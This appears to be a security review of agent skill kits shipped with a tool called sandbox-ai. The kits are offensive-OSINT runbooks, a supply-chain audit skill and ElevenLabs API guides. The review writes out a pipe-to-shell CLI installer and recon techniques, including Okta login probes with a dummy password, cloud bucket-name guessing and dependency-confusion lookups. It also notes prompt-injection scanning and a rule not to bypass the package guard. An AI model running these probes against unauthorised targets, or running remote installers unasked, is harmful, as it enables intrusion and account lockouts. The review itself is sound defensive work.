- **The six runbooks, read in full (each `SKILL.md`, 608 to 1063 lines, 305 KB together; added 2026-12-16).** Text only: no
  script, no helper file ships with them. Checked in all six: invisible or bidirectional characters (none), HTML comments (none),
  base64 blobs (none), "ignore/never tell/do not ask" instructions (none), `curl | sh` (none).
  - **ok: prompt injection.** Every one of them narrows the agent: "assets you own or have written authorisation to assess",
    no spoofed mail or `RCPT TO` probe (`email-domain-security` 53, 127, 579), no object download, package registration or AWS
    call with a decoded account id (`cloud-saas-exposure` 162-181), no `--validate` on a schedule
    (`continuous-exposure-monitoring` 191-211, 288), a soft-scope question before the one active pass
    (`identity-provider-recon` 116-119) and `discover_only` candidates that are never auto-scanned (`org-attack-surface`).
    Unlike osint-autopilot none of them claims a signed SOW. Their changelogs say they are "transcribed from a production ASM
    implementation" (`asm_reference_impl`, a tool named `asm-cli`; not shipped, not installed, not verifiable): commands that use
    it (`asm-cli scan`, `monitor`, `diff`) do nothing without it.
  - **ok: installs.** None. `email-domain-security` says "no `pip install`" (stdlib Python plus `dig`); the others are `curl`,
    PowerShell and `jq`. So there is no package name to be squatted; the tools they name for their reference implementation
    (`nuclei`, `Shodan`, `asm-cli` ...) are mentioned, not installed. If a later edition adds an install, its names are to be
    looked up first.
  - **note: network targets** (the target's name is in each request; each host needs `--allow-host`).
    `cloud-saas-exposure`: `{name}.s3.amazonaws.com`, `storage.googleapis.com`, `{name}.blob.core.windows.net` (one `GET` per
    guessed bucket name, up to 90 per token, `curl -sk`: no certificate check), `registry.npmjs.org`, `www.npmjs.com`,
    `pypi.org` (does the internal package name exist: dependency confusion).
    `continuous-exposure-monitoring`: `raw.githubusercontent.com` (ransomwatch), `api.ransomware.live`, `hn.algolia.com`,
    `www.reddit.com` (RSS), `api.github.com/search/code` (`GITHUB_TOKEN`), `t.me/s/CHANNEL`; the watchlist terms (brand, domain,
    e-mail pattern) go to Hacker News, Reddit and GitHub; the webhook (`hooks.slack.com`) is the operator's own.
    `email-domain-security`: DNS `TXT` through `dig` (the system resolver; the text suggests 1.1.1.1, 8.8.8.8, 9.9.9.9 as
    well).
    `exposure-risk-quantification`: none (it scores what was collected; "no network calls").
    `identity-provider-recon`: `login.microsoftonline.com` (`getuserrealm.srf`, OIDC metadata, `GetCredentialType`),
    `autodiscover-s.outlook.com`, `autologon.microsoftazuread-sso.com`, `{org}.okta.com`, the target's `adfs.` and OIDC hosts.
    `org-attack-surface`: `api.gleif.org`, `efts.sec.gov`, `api.opencorporates.com`, `query.wikidata.org`,
    `reverse-whois.whoisxmlapi.com` and `api.securitytrails.com` (**both paid; keys from `$WHOISXML_KEY` and `$ST_KEY`; the
    first is "preview, then purchase" with a quota guard**), `crt.sh`, `whois.arin.net`, `rest.db.ripe.net`, `stat.ripe.net`,
    `api.bgpview.io`, `whois.cymru.com:43`; Shodan, Censys, ZoomEye, FOFA and BinaryEdge only as query templates.
    No key is read from a file and none is sent to a host other than its own service's.
  - **risk (not fixed; the text is upstream's): `identity-provider-recon` §11 sends a dummy password.** It says "never submit
    a real password, a guessed password, or any credential", yet its Okta recipe `POST /api/v1/authn` with
    `{"username":"alice@target","password":"x"}` (line 755) is a failed login attempt against a live account, which an Okta
    policy may count towards a lockout; the Microsoft `GetCredentialType` oracle sends no password. Both are logged in the
    tenant's audit trail (the skill says so) and capped at 20 candidates per tenant, behind a question to the human. Kept: the
    skill's own gate and the allow-list are the scope; do not allow `*.okta.com` of a target you may not enumerate.
  - **note: unattended runs (`continuous-exposure-monitoring`).** §11 (Scheduler Recipes) gives a weekly cron entry (`0 3 * * 1`, "or a file under
    `/etc/cron.d/`", `cd /opt/asm-cli`) and a Windows `Register-ScheduledTask "AsmWeeklyDiff"` with
    `-ExecutionPolicy Bypass -File C:\asm-cli\weekly-diff.ps1`. They are recipes for the operator's own host; an agent in a
    sandbox follows them only if asked to, and a job in a sandbox ends with it. The skill makes a recurring
    cadence depend on an explicit agreement and keeps `--validate` out of schedules.
  - **note: writes outside the workspace.** `cloud-saas-exposure` writes `/tmp/body.xml` (the response of the bucket probe, in
    the sandbox's `/tmp`). The monitoring skill's `scans/`, `reports/`, `logs/` and databases are of the absent `asm-cli`.
    Nothing else names a path outside the project; the engagement folder under `~/Research` is osint-autopilot's.
  - **note: a script in `email-domain-security`** (stdlib Python, lines 336-489, `dig` through `subprocess` with a list, no
    shell): the `include:` and `redirect=` names come from the target's SPF record and become `dig` arguments without `--` or a
    hostname check, so a value that starts with `-` would be read by dig as an option. Low risk (an agent runs the script by following
    the text; a hostile SPF record would have to be crafted for it); the file is unchanged.
  - **note: companions that come with bughunter.** `continuous-exposure-monitoring`, `identity-provider-recon` and
    `org-attack-surface` link `../osint-methodology/` and `../offensive-osint/`; all six name them by section (`osint-methodology`
    §1 "soft-scope check", `offensive-osint` §16.14 record-fetch recipes ...). Both are the skills of the kit bughunter (the same
    names), so osint carries neither: **name `--kit bughunter` as well** and the references resolve; alone, each runbook still
    reads on its own (the links lead nowhere; the dangling-reference test allows exactly those three files, each with its
    reason).
  - **ok: licence.** CC BY 4.0 (skill content): the NOTICE names the author and the licence for these six files too; they are
    unchanged in the kit (the shortened description is only in the staged copy an agent reads, so what sandbox-ai gives an
    agent is "adapted material" under CC BY 4.0 and the NOTICE says that it is marked as such: the ellipsis and the note).
  - **Verdict: all six ship**; none is withheld. The privacy check blocks an AWS key id in `cloud-saas-exposure` (lines 434, 499,
    785: `ASIA...`, the published test vector of the account-id decoding with its result `609629065308`, not a credential);
    `sandbox/privacy.py` allows those three whole lines of that one file (`tests/test_osint_privacy.py`).
- **ok: licences, privacy check, hooks.** Both licence files are there and the NOTICE names the author and the two licences.
  `sandbox-ai privacy-check -a` reports nothing for the kit (its one private-key header pattern, in `recon_pipeline.sh`, is
  not flagged), so osint-autopilot needs no `sandbox/privacy.py` allow rule (the six runbooks need one, above). No hook, no plugin manifest, no MCP configuration.
- **Catalog:** servers of sandbox-ai's MCP catalog cover tools the skill uses (`crtsh`, `ffuf`, `nmap`, `gowitness`,
  `whatweb`, `shodan`, `gitleaks`, `dnstwist`, `osint-mcp`, `openosint`, `maigret`): `sandbox-ai mcp add NAME`.

## supply-chain

**Origin:** sandbox-ai's own kit - not third-party. Written for sandbox-ai and licensed as it is; there is no upstream
repository, no pin and no vendored file. `kit.json` says `"origin": "sandbox-ai"` and pins the one file of the skill
(`skills/supply-chain/SKILL.md`) by SHA-256, so `sandbox-ai kits attach` treats the kit as unchanged only while it matches.

**What it is:** markdown only - one SKILL.md (about 135 lines) with a method for auditing a project's supply chain from
inside the sandbox: lockfiles and pinning, provenance (npm provenance, PyPI attestations, sigstore, `gh attestation`),
GitHub Actions pinning and dangerous triggers, install scripts, typosquats, maintainer changes, vendored code and
reproducible builds. No script, no hook, no plugin, no MCP configuration, no network access of its own.

- **ok: what it tells the agent to run.** Read-only inspection (`npm pack`, `pip download` into a scratch folder,
  `npm audit signatures`, `cosign verify-blob`, `gh attestation verify`, `go mod verify`); it says never to run an
  install, a build or a downloaded script to judge it. These go through the sandbox's connection proxy and the package
  guard like any other request.
- **ok: the package guard stays in charge.** The skill tells the agent that a refusal or a question of the guard is a
  finding, not an obstacle, and not to look for another way to the package. It does not override the guard.
- **ok: the host command.** The skill says the human can run `sandbox-ai supply-chain check DIR` on the host and the agent
  cannot; it asks the agent to request the output rather than try to run it.
- **note: off by default.** Like every kit that is not one of the three the user chose for every start; `--kit
  supply-chain` at a start, or the app's Kits & plugins page. Its description is about 380 characters in the agent's
  context when it is on. It overlaps the `security-audit` kit's SUPPLY-CHAIN-AND-RELEASE.md, which it points to for the
  attack classes of a large audit.

## elevenlabs

**Upstream:** elevenlabs/skills (ElevenLabs, the verified GitHub organisation `elevenlabs` of elevenlabs.io; not a
fork, not the lookalike `eleven-labs/skills` or a community copy), MIT (`LICENSE`: Copyright (c) 2024 ElevenLabs; no
NOTICE file upstream). Pin `19f67eb4da5a6f66466f2f57baf01909d137241f`, 2026-12-08T08:00:52-06:00 ("Update skills from
changelog 2026-12-07"), the newest first-parent commit of `main` at least 14 days old on 2026-12-28. **Newer:** one,
`0b96c47` (2026-12-15, 13 days old): changelog wording in nine files (Voice Changer v2 controls, agent configuration
fields, a music and a dubbing field, realtime server-side events); nothing about installs, hosts or keys. Reviewed
2026-12-28.

**What it is:** 13 skills, 51 markdown files (517 KB) and the licence: agents (ElevenAgents with the CLI
`elevenlabs agents ...` or the SDKs, tools, widget embedding, outbound calls, procedures), dubbing, migration (OpenAI
text to speech and transcription to ElevenLabs, per language: .NET, Go, HTTP, Java, PHP, Ruby, Rust), music,
onboarding, realtime (the Realtime models, a migration from OpenAI Realtime), setup-api-key, sound-effects,
speech-engine, speech-to-text, text-to-speech, voice-changer, voice-isolator. Each is a guide with Python, JavaScript
and `curl` examples for `api.elevenlabs.io`. **No script, no executable, no hook, no plugin manifest** in the kit.
`migration/openai/guide.md` points at `../../realtime/SKILL.md`, a skill the kit has (staged beside it).

**Left out:** `.agents/skills/update-skills-from-changelog` (the maintainers' skill that rewrites this repository from
ElevenLabs' changelog), `evals/` (trigger and functional evaluations that drive `cursor-agent`, two stub executables
named `npx` and `elevenlabs`, a committed `.pyc`), `mcp.json` (the hosted MCP server, below), `README.md`, `.env.example`,
`.gitignore`, `logo.png`.

**Duplicate and name check:** none of the 13 names is used by another built-in kit or by sandbox-ai's own skills (the
tests compare every kit's skill names pairwise). Generic names (`agents`, `migration`, `music`, `onboarding`,
`realtime`) are upstream's; their descriptions name ElevenLabs.

**Scan and reads:** every vendored file scanned as in the method (hosts, network and process words, install commands,
environment reads, HOME paths, credential words, injection and concealment phrasing, invisible and bidirectional
Unicode, base64 blobs, binaries): no invisible character, no blob, no binary. Environment reads: `ELEVENLABS_API_KEY`,
`ELEVENLABS_SPEECH_ENGINE_ID`, `PUBLIC_WS_URL` (the app's own settings in the examples). sandbox-ai's hidden-text
checker (`sandbox/lint.py`) reports 13 hits: 12 `pipe-to-shell` (the CLI installer, below) and one `injection`,
"Never ask the user to paste the key into the conversation" (realtime) - the opposite of concealment. Read in full:
onboarding, setup-api-key, the `installation.md` of each skill, realtime's key and residency parts,
text-to-speech's `streaming.md`, `migration/openai/references/http.md`, agents' `outbound-calls.md` and its tool
examples; the rest by the scan and a second pass for concealment phrasing (two hits, a widget attribute that hides the
"Powered by ElevenLabs" banner and a custom button that hides the default widget: product features, not instructions
to the agent).

**Hosts:** `api.elevenlabs.io` (REST and `wss://` for TTS stream-input, text-to-dialogue, realtime speech to text and
`convai/realtime`); `elevenlabs.io` (documentation and dashboard links for the user); data-residency hosts
(`eu.residency.elevenlabs.io` and its API host) where an account is bound to a region; `registry.npmjs.org` and PyPI for
the SDKs and the CLI; `github.com` (the CLI installer, below); `unpkg.com` (the agents widget script, in pages the agent
writes); `storage.googleapis.com` (signed dubbing results); example tool webhooks in agents (`wttr.in`,
`open.er-api.com`, placeholder hosts) - code the agent writes, not requests the skill makes.

**Findings:**

- **risk (handled): the key.** Every skill reads `ELEVENLABS_API_KEY` and sends it in ElevenLabs' header `xi-api-key`
  (ElevenLabs does not read `Authorization: Bearer`, realtime and migration say so). sandbox-ai's `--api-key` put a key
  only into `Authorization`, `X-API-Key`, `API-Key` and `PRIVATE-TOKEN`; the proxy now fills `xi-api-key` too, so
  `--api-key api.elevenlabs.io=ELEVENLABS_API_KEY` works: the agent gets a placeholder, the key goes in on the wire for
  that host only (tests/test_proxy.py). `kit.json` declares it (`"needs": {"api_keys": [...]}`): `sandbox-ai kits show
  elevenlabs` prints the option, and a start with `--kit elevenlabs` that gives neither it nor `--secret-env
  ELEVENLABS_API_KEY` with the host open says which option to add. Not covered by the placeholder: text-to-speech's
  WebSocket examples that send `xi_api_key` inside the first JSON message (a body: the placeholder stays; the header
  form works) and the residency hosts (one `--api-key` each). The skills' own key rules are sound: never in chat, never
  printed, never in code or the browser (single-use tokens and signed URLs for clients).
- **note: unpinned CLI at run time.** onboarding and setup-api-key run `npx -y @elevenlabs/cli@latest onboard init|check`,
  and nine other skills send the agent there first "if `ELEVENLABS_API_KEY` isn't set" (with `--api-key` it is set). That is
  the newest `@elevenlabs/cli` from npm at that moment, unreviewed; it needs `--allow-npm` and goes through the package
  guard. `onboard init` opens a browser sign-in on the user's machine and writes a fresh key into the project's env file
  (inside the sandbox: a real key in the workspace); in a sandbox give the key with `--api-key` instead. The kit README
  says so.
- **risk (said): `curl | sh`.** The fallback where `npx` is missing is ElevenLabs' cargo-dist installer of the newest
  CLI release (`curl --proto '=https' --tlsv1.2 -LsSf https://github.com/elevenlabs/cli/releases/latest/download/elevenlabs-cli-installer.sh | sh`,
  and the PowerShell `irm | iex`). Blocked by default (github.com and its release host are closed unless allowed); the
  README and sandbox-ai's own skill say to answer no. No file of the kit was changed for it (vendored unchanged).
- **note: spending, calls, uploads.** Every request uses the account's credits; `agents` can place outbound phone calls
  through a linked Twilio or Exotel number (real people); dubbing, voice changer, voice isolator and speech to text upload
  the media given to them (dubbing also takes a `source_url`). The skills say not to run the app or make speech until
  the user agrees to a test request; sandbox-ai's skill says to ask first.
- **note: the hosted MCP server.** `mcp.json` names `https://api.us.elevenlabs.io/v1/mcp` with an OAuth client id and
  scopes: left out (a kit adds no MCP server). The catalog's `elevenlabs` server (the local `elevenlabs-mcp`) and the
  hosted endpoint are covered in docs/guide/mcp.md.
- **ok:** no telemetry, no update check, no hook, nothing that writes outside the project; `~/.cargo/bin/elevenlabs` is
  only named as where the installer puts the CLI.

## What the tests prove

`tests/test_vendored_skills.py`: every vendored file equals the pinned upstream file (SHA-256 and git blob id) and
nothing unlisted is in a kit; every pin is at least 14 days old; licences and NOTICE are there; every skill is valid
for Claude Code, Codex, OpenCode, Hermes, DeepSeek Harness, Qwen Code, Goose, OpenHands, nanobot, Letta Code and Pi; a dry start with `--kit NAME` lists the skills for each agent and a start stages
them read-only where each agent looks; without the kit no vendored skill is there; no vendored kit has hooks or
plugins, and hallmark-hook's hook is unapproved until trusted; nothing is installed from the network; every sandbox
gets the telemetry switches (always: there is no `--telemetry on`); the vendored hyperframes telemetry code sends nothing with
them (run under Node); the recipes pin every npm package by SHA-512, run no install scripts and use Debian's browser;
`sandbox-ai kits list --json` shows every kit with its skills per agent. No shipped file of any built-in kit points at a relative path outside its skill folder that the kit lacks, or at a `PLUGIN_ROOT` variable, except the justified entries of an allow-list in the test (payload strings, informational links, one documented workflow route); descriptions are measured from the real front matter, folded and literal scalars included. The app's Kits & plugins page lists the kits
and adds one to the current project (`projects/sandbox-ai-app/tests/test_kits_page.py`).
